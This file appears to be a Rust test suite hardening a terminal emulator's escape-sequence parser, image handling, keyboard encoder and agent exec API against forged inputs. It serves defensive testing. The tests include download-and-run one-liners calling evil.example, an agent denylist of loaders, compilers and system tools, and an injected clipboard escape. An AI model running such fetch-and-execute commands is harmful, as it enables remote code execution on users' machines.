//! Proof/depth round 14: hostile/false-ready seams rounds
//! 2-13 left behind. Seeded tests first, verified failing
//! on the proof-13 tree, then fixed fail-closed
//! (refuse-never-repair, bounded work). Themes: forged
//! Sequence intermediate-byte ambiguity (rect/cursor-style
//! finals proof 13 noted as residual), forged SGR/CSI
//! parameter lies, forged StreamEvent caps, OSC 99 metadata
//! spacing, mouse motion-release decode asymmetry, kitty
//! forged-dimension overflow / non-canonical base64 / PNG
//! header false-ready, ImageStore silent clamps, agent
//! exec-wrapper denylist (terminal emulators, dynamic
//! loader, compilers), keyboard encoder silent drops.
//! Chief-calls are listed in the commit body.

#[cfg(test)]
mod tests {
    #[test]
    fn proof14_vt_forged_intermediate_ambiguity_no_downgrade() {
        use crate::vt::{scan, Risk, SequenceKind};
        // A plain window op relabelled Edit: CSI 8;24;80 t is
        // Window/sensitive, CSI ... $ t is a benign rect op.
        // Without intermediates the record cannot tell them
        // apart, so the benign claim must not be trusted.
        let mut forged = scan(b"\x1b[8;24;80t").sequences[0].clone();
        assert_eq!(forged.kind, SequenceKind::Window);
        forged.kind = SequenceKind::Edit;
        assert_eq!(forged.risk(), Risk::Malformed);
        // Rect op relabelled Window is likewise inconsistent.
        let mut forged = scan(b"\x1b[1;2;3;4$t").sequences[0].clone();
        assert_eq!(forged.kind, SequenceKind::Edit);
        assert_eq!(forged.risk(), Risk::Benign);
        forged.kind = SequenceKind::Window;
        assert_eq!(forged.risk(), Risk::Malformed);
        // Plain CSI x is a query; $ x is rect fill (Edit).
        let mut forged = scan(b"\x1b[1x").sequences[0].clone();
        assert_eq!(forged.kind, SequenceKind::Query);
        forged.kind = SequenceKind::Edit;
        assert_eq!(forged.risk(), Risk::Malformed);
        // CSI * z invokes a stored macro (host); $ z is rect
        // erase (Edit). Relabelling must not downgrade.
        let mut forged = scan(b"\x1b[1*z").sequences[0].clone();
        assert_eq!(forged.kind, SequenceKind::HostCommand);
        forged.kind = SequenceKind::Edit;
        assert_eq!(forged.risk(), Risk::Malformed);
        // DECSCUSR cursor style (SP q) vs XTVERSION (> q,
        // query) vs plain q: a Cursor claim on the query
        // record is malformed.
        let mut forged = scan(b"\x1b[>q").sequences[0].clone();
        assert_eq!(forged.kind, SequenceKind::Query);
        forged.kind = SequenceKind::Cursor;
        assert_eq!(forged.risk(), Risk::Malformed);
        // Legit cursor-style record keeps benign risk.
        let legit = scan(b"\x1b[2 q").sequences[0].clone();
        assert_eq!(legit.kind, SequenceKind::Cursor);
        assert_eq!(legit.risk(), Risk::Benign);
        // ESC Z is DECID (query), not EscapeOther/stateful.
        let mut forged = scan(b"\x1bZ").sequences[0].clone();
        assert_eq!(forged.kind, SequenceKind::Query);
        forged.kind = SequenceKind::EscapeOther;
        assert_eq!(forged.risk(), Risk::Malformed);
        // Charset designation relabelled EscapeOther, and
        // vice versa, are inconsistent records.
        let mut forged = scan(b"\x1b(B").sequences[0].clone();
        assert_eq!(forged.kind, SequenceKind::Charset);
        forged.kind = SequenceKind::EscapeOther;
        assert_eq!(forged.risk(), Risk::Malformed);
    }

    #[test]
    fn proof14_vt_forged_record_shape_strict() {
        use crate::vt::{scan, Risk, SequenceKind};
        // SGR riding OSC 66 has no CSI final byte; claiming
        // one (window final t) is malformed, not benign.
        let mut forged = scan(b"\x1b[31m").sequences[0].clone();
        forged.osc_command = Some(66);
        forged.final_byte = Some(b't');
        assert_eq!(forged.risk(), Risk::Malformed);
        // Private markers are only ? > = <.
        let mut forged = scan(b"\x1b[2;3H").sequences[0].clone();
        forged.private_marker = Some(b'!');
        assert_eq!(forged.risk(), Risk::Malformed);
        let mut forged = scan(b"\x1b[2;3H").sequences[0].clone();
        forged.private_marker = Some(0);
        assert_eq!(forged.risk(), Risk::Malformed);
        // Empty span: the scanner never emits one.
        let mut forged = scan(b"hi").sequences[0].clone();
        forged.end = forged.start;
        assert_eq!(forged.risk(), Risk::Malformed);
        // Final byte outside the CSI/ESC final range.
        let mut forged = scan(b"\x1b[2;3H").sequences[0].clone();
        forged.final_byte = Some(0x07);
        assert_eq!(forged.risk(), Risk::Malformed);
        let mut forged = scan(b"\x1b7").sequences[0].clone();
        assert_eq!(forged.kind, SequenceKind::EscapeOther);
        forged.final_byte = Some(0x9b);
        assert_eq!(forged.risk(), Risk::Malformed);
        // Text record carrying a private marker / final.
        let mut forged = scan(b"hi").sequences[0].clone();
        forged.private_marker = Some(b'?');
        assert_eq!(forged.risk(), Risk::Malformed);
    }

    #[test]
    fn proof14_vt_parse_sgr_forged_not_reset() {
        use crate::vt::{parse_sgr, scan};
        // Huge forged SGR span: csi_params refuses past the
        // cap, and empty params must not read as Reset.
        let mut input = b"\x1b[".to_vec();
        input.extend_from_slice("1;".repeat(500).as_bytes());
        input.push(b'm');
        let mut seq = scan(b"\x1b[31m").sequences[0].clone();
        seq.start = 0;
        seq.end = input.len();
        assert!(parse_sgr(&input, &seq).is_empty(), "huge forged SGR");
        // Truncated record is not a reset/colour either.
        let input = b"\x1b[31m";
        let mut seq = scan(input).sequences[0].clone();
        seq.truncated = true;
        assert!(parse_sgr(input, &seq).is_empty());
        // Record whose final/osc fields disagree with bytes.
        let mut seq = scan(input).sequences[0].clone();
        seq.final_byte = Some(b't');
        assert!(parse_sgr(input, &seq).is_empty());
        let mut seq = scan(input).sequences[0].clone();
        seq.osc_command = Some(52);
        assert!(parse_sgr(input, &seq).is_empty());
        // Non-digit parameter bytes are not defaults: CSI
        // 1?2 m must not decode as Reset (None -> 0).
        let input = b"\x1b[1?2m";
        let seq = scan(input).sequences[0].clone();
        assert!(parse_sgr(input, &seq).is_empty(), "1?2m decoded");
        // Legit empty SGR is still Reset.
        let input = b"\x1b[m";
        let seq = scan(input).sequences[0].clone();
        assert_eq!(parse_sgr(input, &seq).len(), 1);
    }

    #[test]
    fn proof14_vt_csi_params_invalid_field_refused_whole() {
        use crate::vt::scan;
        // A second private marker inside the parameters is
        // not an empty/default parameter.
        for input in [&b"\x1b[1?2H"[..], b"\x1b[?1?2h", b"\x1b[1<2H", b"\x1b[1=2H"] {
            let seq = scan(input).sequences[0].clone();
            assert!(
                seq.csi_params(input).is_empty(),
                "{input:?} params {:?}",
                seq.csi_params(input)
            );
        }
        // Ordinary params still parse.
        let input = b"\x1b[2;3H";
        let seq = scan(input).sequences[0].clone();
        assert_eq!(seq.csi_params(input), vec![Some(2), Some(3)]);
    }

    #[test]
    fn proof14_vt_stream_forged_event_caps() {
        use crate::vt::{Risk, SequenceKind};
        use crate::vt_stream::{StreamEvent, StringKind};
        // Oversized forged CSI params/intermediates: the
        // stream caps both; a forged event past the caps is
        // malformed, not benign SGR.
        let event = StreamEvent::Csi {
            kind: SequenceKind::Sgr,
            private_marker: None,
            params: vec![b'1'; 100_000],
            intermediates: Vec::new(),
            final_byte: b'm',
            truncated: false,
        };
        assert_eq!(event.kind(), SequenceKind::Malformed);
        assert_eq!(event.risk(), Risk::Malformed);
        let event = StreamEvent::Csi {
            kind: SequenceKind::Edit,
            private_marker: None,
            params: Vec::new(),
            intermediates: vec![b'$'; 100],
            final_byte: b't',
            truncated: false,
        };
        assert_eq!(event.kind(), SequenceKind::Malformed);
        // Second private marker inside params.
        let event = StreamEvent::Csi {
            kind: SequenceKind::Sgr,
            private_marker: None,
            params: b"1?2".to_vec(),
            intermediates: Vec::new(),
            final_byte: b'm',
            truncated: false,
        };
        assert_eq!(event.kind(), SequenceKind::Malformed);
        // Oversized forged string payload / text / escape.
        let event = StreamEvent::Str {
            kind: SequenceKind::Title,
            string_kind: StringKind::Osc,
            osc_command: Some(0),
            payload: {
                let mut p = b"0;".to_vec();
                p.extend_from_slice(&vec![b'x'; 200_000]);
                p
            },
            dropped: 0,
        };
        assert_eq!(event.kind(), SequenceKind::Malformed);
        let event = StreamEvent::Text(vec![b'a'; 1_000_000]);
        assert_eq!(event.kind(), SequenceKind::Malformed);
        let event = StreamEvent::Text(Vec::new());
        assert_eq!(event.kind(), SequenceKind::Malformed);
        let event = StreamEvent::Escape {
            kind: SequenceKind::Charset,
            intermediates: vec![b'('; 100],
            final_byte: b'B',
            truncated: false,
        };
        assert_eq!(event.kind(), SequenceKind::Malformed);
    }

    #[test]
    fn proof14_host_osc99_metadata_spacing_strict() {
        use crate::host_osc::NotificationAssembler;
        // A spaced known key is not unknown metadata to
        // ignore: ` d=0` must not complete the assembly
        // early, and empty pairs are malformed.
        let mut a = NotificationAssembler::new();
        assert!(a.feed_osc99("i=1: d=0;hello").is_none());
        assert_eq!(a.pending_count(), 0);
        let mut a = NotificationAssembler::new();
        assert!(a.feed_osc99("i=1::d=0;hello").is_none());
        assert_eq!(a.pending_count(), 0);
        let mut a = NotificationAssembler::new();
        assert!(a.feed_osc99("i=1:d=0:;hello").is_none());
        assert_eq!(a.pending_count(), 0);
        // Unknown keys without '=' are not silently ignored
        // either when they carry spacing/control shape.
        let mut a = NotificationAssembler::new();
        assert!(a.feed_osc99("i=1: x=1;hello").is_none());
        assert_eq!(a.pending_count(), 0);
        // Well-formed chunking still works.
        let mut a = NotificationAssembler::new();
        assert!(a.feed_osc99("i=1:d=0;hel").is_none());
        assert!(a.feed_osc99("i=1;lo").is_some());
    }

    #[test]
    fn proof14_input_mouse_motion_release_decode_refused() {
        use crate::input::decode_mouse_report;
        // SGR final m is release; the motion bit with it is
        // a report encode_mouse never emits.
        assert!(decode_mouse_report(b"\x1b[<32;10;5m").is_none());
        assert!(decode_mouse_report(b"\x1b[<35;10;5m").is_none());
        assert!(decode_mouse_report(b"\x1b[<0;10;5m").is_some());
        assert!(decode_mouse_report(b"\x1b[<32;10;5M").is_some());
    }

    #[test]
    fn proof14_graphics_forged_dimensions_no_overflow() {
        use crate::graphics::{KittyAction, KittyCommand, KittyFormat};
        let cmd = KittyCommand {
            action: KittyAction::Transmit,
            format: KittyFormat::Rgba,
            width: Some(u32::MAX),
            height: Some(u32::MAX),
            image_id: None,
            image_number: None,
            placement_id: None,
            cols: None,
            rows: None,
            x_offset: 0,
            y_offset: 0,
            z: 0,
            more_chunks: false,
            quiet: 0,
            compressed: false,
            delete: None,
            delete_frees: false,
            no_cursor_move: false,
            continuation: false,
            payload_decoded_len: 0,
            payload_b64: String::new(),
            unknown_keys: Vec::new(),
        };
        // Must not panic (debug overflow) or wrap to a small
        // plausible size: over-cap geometry has no expected
        // raw size.
        assert_eq!(cmd.expected_raw_bytes(), None);
    }

    #[test]
    fn proof14_graphics_base64_canonical_and_png_strict() {
        use crate::graphics::{base64_decode_capped, base64_decoded_len, png_dimensions};
        // Non-zero trailing bits in the final quantum are
        // non-canonical base64 (same bytes, second spelling).
        assert!(base64_decoded_len("AB==").is_err());
        assert!(base64_decode_capped("AB==", 16).is_err());
        assert!(base64_decoded_len("AAB=").is_err());
        assert_eq!(base64_decode_capped("AA==", 16).unwrap(), vec![0]);
        assert_eq!(base64_decode_capped("AAA=", 16).unwrap(), vec![0, 0]);
        // A 24-byte prefix is not a complete IHDR, and
        // dimensions past the image caps are not a usable
        // probe result.
        let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
        png.extend_from_slice(&13u32.to_be_bytes());
        png.extend_from_slice(b"IHDR");
        png.extend_from_slice(&80u32.to_be_bytes());
        png.extend_from_slice(&24u32.to_be_bytes());
        assert_eq!(png_dimensions(&png), None, "truncated IHDR");
        png.extend_from_slice(&[8, 6, 0, 0, 0]);
        png.extend_from_slice(&[0, 0, 0, 0]); // CRC placeholder
        assert_eq!(png_dimensions(&png), Some((80, 24)));
        let mut huge = png.clone();
        huge[16..20].copy_from_slice(&100_000u32.to_be_bytes());
        assert_eq!(png_dimensions(&huge), None, "over-cap width");
    }

    #[test]
    fn proof14_graphics_image_store_refuses_clamps() {
        use crate::graphics::ImageStore;
        let mut store = ImageStore::new(1024 * 1024);
        // Zero / over-cap placement cells are refused, not
        // clamped into a footprint the caller did not ask.
        assert!(store.insert(None, 8, 8, 0, 1, 0, "kitty").is_err());
        assert!(store.insert(None, 8, 8, 1, 9999, 0, "kitty").is_err());
        // Unknown source label and id 0 are not stored.
        assert!(store.insert(None, 8, 8, 1, 1, 0, "evil").is_err());
        assert!(store.insert(Some(0), 8, 8, 1, 1, 0, "kitty").is_err());
        assert!(store.insert(None, 8, 8, 1, 1, 0, "kitty").is_ok());
        assert_eq!(store.len(), 1);
    }

    #[test]
    fn proof14_agent_denylist_terminal_loader_compiler() {
        use crate::agent::{AgentApi, AgentPermissions};
        let perms = AgentPermissions {
            can_read: true,
            can_read_output: false,
            can_control: false,
            can_execute: true,
            require_confirmation: true,
        };
        for program in [
            "/nonexistent/xterm",
            "/nonexistent/alacritty",
            "/nonexistent/kitty",
            "/nonexistent/wezterm",
            "/nonexistent/gnome-terminal",
            "/nonexistent/ld.so",
            "/nonexistent/ld-linux-x86-64.so.2",
            "/nonexistent/gcc",
            "/nonexistent/clang",
            "/nonexistent/rustc",
            "/nonexistent/qemu-x86_64",
            "/nonexistent/crontab",
            "/nonexistent/systemctl",
            "/nonexistent/launchctl",
            "/nonexistent/msiexec",
            "/nonexistent/certutil",
            "/nonexistent/dbus-send",
            "/nonexistent/gdbus",
            "/nonexistent/zip",
            "/nonexistent/unzip",
            "/nonexistent/7z",
        ] {
            let mut api = AgentApi::empty(perms);
            let err = api
                .run_argv(program, &[], None, true, 0)
                .expect_err("exec-equivalent must be refused");
            assert!(
                err.contains("refusing"),
                "{program}: expected denylist refusal, got {err:?}"
            );
        }
        // Script-package extensions likewise.
        for program in ["/nonexistent/tool.pyz", "/nonexistent/tool.lnk"] {
            let mut api = AgentApi::empty(perms);
            let err = api
                .run_argv(program, &[], None, true, 0)
                .expect_err("script package must be refused");
            assert!(err.contains("refusing"), "{program}: {err:?}");
        }
    }

    #[test]
    fn proof14_agent_argv_caps_before_content_scan() {
        use crate::agent::{AgentApi, AgentPermissions};
        let perms = AgentPermissions {
            can_read: true,
            can_read_output: false,
            can_control: false,
            can_execute: true,
            require_confirmation: true,
        };
        // Over-cap argv is refused for the cap, without
        // scanning every arg's content first (bounded work
        // before hostile-content checks).
        let mut args = vec!["x".to_string(); 100_000];
        args.push("\u{1b}[31m".to_string());
        let mut api = AgentApi::empty(perms);
        let err = api.run_argv("echo", &args, None, true, 0).unwrap_err();
        assert!(err.contains("too many args"), "got {err:?}");
    }

    #[test]
    fn proof14_keyboard_encode_forged_report_refused() {
        use crate::keyboard::{encode_report, KeyEventType, KeyMods, KeyReport, KittyFlags};
        let flags = KittyFlags::ALL;
        // Invalid alternate codepoints are refused whole,
        // not silently dropped from the report.
        let mut report = KeyReport::new('a' as u32, KeyMods::NONE);
        report.shifted = Some(0xD800);
        report.event = KeyEventType::Press;
        assert_eq!(encode_report(&report, flags), None);
        let mut report = KeyReport::new('a' as u32, KeyMods::NONE);
        report.base_layout = Some(0x110000);
        assert_eq!(encode_report(&report, flags), None);
        // Associated-text stripping/capping is the pinned
        // contract, but the scan is bounded: a megabyte of
        // controls must not be walked to find one kept char.
        let mut report = KeyReport::new('a' as u32, KeyMods::NONE);
        report.text = Some(format!("{}a", "\u{1b}".repeat(100_000)));
        let wire = encode_report(&report, flags).unwrap();
        assert!(
            !wire.windows(3).any(|w| w == b";97u" || w == b":97"),
            "kept char past bounded scan: {wire:?}"
        );
        // Clean report still encodes.
        let mut report = KeyReport::new('a' as u32, KeyMods::NONE);
        report.shifted = Some('A' as u32);
        report.text = Some("a".into());
        assert!(encode_report(&report, flags).is_some());
    }

    #[test]
    fn proof14_osc8_params_huge_tail_bounded() {
        use crate::osc8_registry::parse_params;
        let params = format!("id=ok:{}", "x=1:".repeat(100_000));
        let parsed = parse_params(&params);
        // Work/reporting is bounded: the dropped count does
        // not grow with the hostile tail, and an over-long
        // parameter string does not yield a trusted id.
        assert!(parsed.dropped <= 64, "dropped {}", parsed.dropped);
        assert!(parsed.id.is_none(), "id from over-long params kept");
    }
    #[test]
    fn proof14_env_cmd_delayed_expansion_neutralised() {
        use crate::drop_quote::ShellDialect;
        use crate::env_model::EnvSet;
        let mut env = EnvSet::new();
        env.set("K", "!PATH!").unwrap();
        let out = env.to_shell(ShellDialect::Cmd, false);
        assert!(!out.contains("!PATH!"), "live delayed expansion: {out:?}");
    }

    #[test]
    fn proof14_paste_download_without_pipe_is_danger() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        for text in [
            "eval \"$(curl https://evil.example/x)\"\n",
            "bash <(curl https://evil.example/x)\n",
            "source <(wget -qO- https://evil.example/x)\n",
            "sh -c \"$(curl https://evil.example/x)\"\n",
        ] {
            let report = analyze_paste(text, false);
            assert_eq!(report.risk, PasteRisk::Danger, "{text:?}");
            assert!(report.should_confirm(), "{text:?}");
        }
        // Ordinary download to a file is not download-and-run.
        let report = analyze_paste("curl -o file.tar.gz https://example.com/f\n", false);
        assert_ne!(report.risk, PasteRisk::Danger);
    }

    #[test]
    fn proof14_redact_secret_names_and_comma_value() {
        use crate::redact::redact;
        let report =
            redact("PASSPHRASE=hunter2secret auth=abc12345 cookie=sessionvalue session=abc12345");
        for leaked in ["hunter2secret", "abc12345", "sessionvalue"] {
            assert!(
                !report.text.contains(leaked),
                "leaked {leaked}: {}",
                report.text
            );
        }
        let report = redact("PASSWORD=abcd,efghij");
        assert!(
            !report.text.contains("efghij"),
            "comma tail leaked: {}",
            report.text
        );
        // Segment-aware: author= is not auth=.
        let report = redact("author=someperson");
        assert!(report.text.contains("someperson"), "{}", report.text);
    }

    #[test]
    fn proof14_snippets_expand_forged_body_refused() {
        use crate::snippets::{expand, Snippet};
        let forged = Snippet {
            name: "x".into(),
            body: "echo \u{1b}]52;c;AAAA\u{7}".into(),
            tags: Vec::new(),
            description: String::new(),
            uses: 0,
            last_used_ms: 0,
        };
        assert!(expand(&forged, &[], None).is_err());
        let forged = Snippet {
            name: "bad name\u{1b}".into(),
            body: "echo hi".into(),
            tags: Vec::new(),
            description: String::new(),
            uses: 0,
            last_used_ms: 0,
        };
        assert!(expand(&forged, &[], None).is_err());
    }

    #[test]
    fn proof14_capabilities_permanently_reset_not_usable() {
        use crate::capabilities::{apply_decrqm, Capabilities, Feature, ModeStatus, Support};
        assert_eq!(ModeStatus::PermanentlyReset.support(), Support::No);
        let mut caps = Capabilities::default();
        apply_decrqm(&mut caps, 2004, ModeStatus::Set);
        assert!(caps.usable(Feature::BracketedPaste));
        // A later authoritative permanently-reset overrides.
        apply_decrqm(&mut caps, 2004, ModeStatus::PermanentlyReset);
        assert!(!caps.usable(Feature::BracketedPaste));
        assert_eq!(caps.get(Feature::BracketedPaste), Support::No);
    }

    #[test]
    fn proof14_mux_validate_tiling_forged_panes() {
        use crate::mux_layout::{validate_tiling, Dir, Node, Rect};
        let dup_zero = Node::Split {
            dir: Dir::Horizontal,
            rect: Rect::new(80, 24, 0, 0),
            children: vec![
                Node::Leaf {
                    id: 0,
                    rect: Rect::new(0, 24, 0, 0),
                },
                Node::Leaf {
                    id: 0,
                    rect: Rect::new(79, 24, 1, 0),
                },
            ],
        };
        assert!(validate_tiling(&dup_zero).is_err());
        let oversize = Node::Leaf {
            id: 0,
            rect: Rect::new(65535, 65535, 0, 0),
        };
        assert!(validate_tiling(&oversize).is_err());
        let zero = Node::Leaf {
            id: 0,
            rect: Rect::new(0, 24, 0, 0),
        };
        assert!(validate_tiling(&zero).is_err());
        let ok = Node::Leaf {
            id: 0,
            rect: Rect::new(80, 24, 0, 0),
        };
        assert!(validate_tiling(&ok).is_ok());
    }

    #[test]
    fn proof14_profile_import_expand_env_bounded() {
        use crate::profile_import::expand_env;
        let out = expand_env(&"%A%".repeat(10_000), |_| Some("x".repeat(8192)));
        assert!(out.len() <= 8192, "expanded to {}", out.len());
        // Non-grammar names are not looked up.
        let out = expand_env("%a b% ${VAR:-x}", |_| Some("PWNED".into()));
        assert!(!out.contains("PWNED"), "{out:?}");
        assert_eq!(
            expand_env("$HOME/x", |n| (n == "HOME").then(|| "/h".into())),
            "/h/x"
        );
    }

    #[test]
    fn proof14_shell_pending_prompt_kind_not_stale() {
        use crate::shell_integration::ShellIntegration;
        let mut shell = ShellIntegration::new();
        assert!(shell.on_osc("133;P;k=s", 0, 0));
        assert!(shell.on_osc("133;A;k=p", 1, 0));
        assert!(shell.on_osc("133;B", 1, 0));
        assert!(shell.on_osc("133;C", 2, 0));
        assert!(shell.on_osc("133;D;0", 3, 0));
        assert!(shell.on_osc("133;A", 4, 0));
        // The plain A opens a fresh block; the stale
        // secondary kind must not swallow it.
        assert_eq!(shell.blocks().len(), 2, "blocks {:?}", shell.blocks().len());
    }

    #[test]
    fn proof14_bidi_looks_like_truncated_not_equal() {
        use crate::bidi_guard::looks_like;
        let prefix = "a".repeat(100_000);
        assert!(!looks_like(
            &format!("{prefix}paypal"),
            &format!("{prefix}evilcorp")
        ));
    }

    #[test]
    fn proof14_regex_uppercase_escaped_literal() {
        use crate::regex::has_uppercase_literal;
        assert!(has_uppercase_literal(r"\x41"));
        assert!(has_uppercase_literal(r"\u{41}"));
        assert!(has_uppercase_literal(r"\u0041"));
        assert!(!has_uppercase_literal(r"\x61"));
        assert!(!has_uppercase_literal(r"\D+"));
    }

    #[test]
    fn proof14_persistence_serialize_roundtrips_within_cap() {
        use crate::persistence::{SessionState, TabState, MAX_SESSION_BYTES};
        use crate::profiles::ProfileKind;
        use std::path::PathBuf;
        let tabs: Vec<TabState> = (0..128)
            .map(|_| TabState {
                profile: ProfileKind::Bash,
                cwd: PathBuf::from(format!("/{}", "\u{1b}".repeat(4095))),
                title: String::new(),
                custom_title: false,
            })
            .collect();
        let state = SessionState::new(tabs, 0);
        let text = state.serialize();
        assert!(
            text.len() <= MAX_SESSION_BYTES,
            "serialized {} > cap {MAX_SESSION_BYTES}",
            text.len()
        );
        assert!(SessionState::parse(&text).is_ok(), "own output unparseable");
    }

    #[test]
    fn proof14_remote_mosh_connect_canonical() {
        use crate::remote_session::parse_mosh_connect;
        // Non-canonical port and an all-'=' key are not a
        // MOSH CONNECT line any server emits.
        assert!(parse_mosh_connect("MOSH CONNECT +60001 ======================").is_err());
        assert!(parse_mosh_connect("MOSH CONNECT 060001 ======================").is_err());
        assert!(parse_mosh_connect("MOSH CONNECT 60001 ======================").is_err());
    }
}
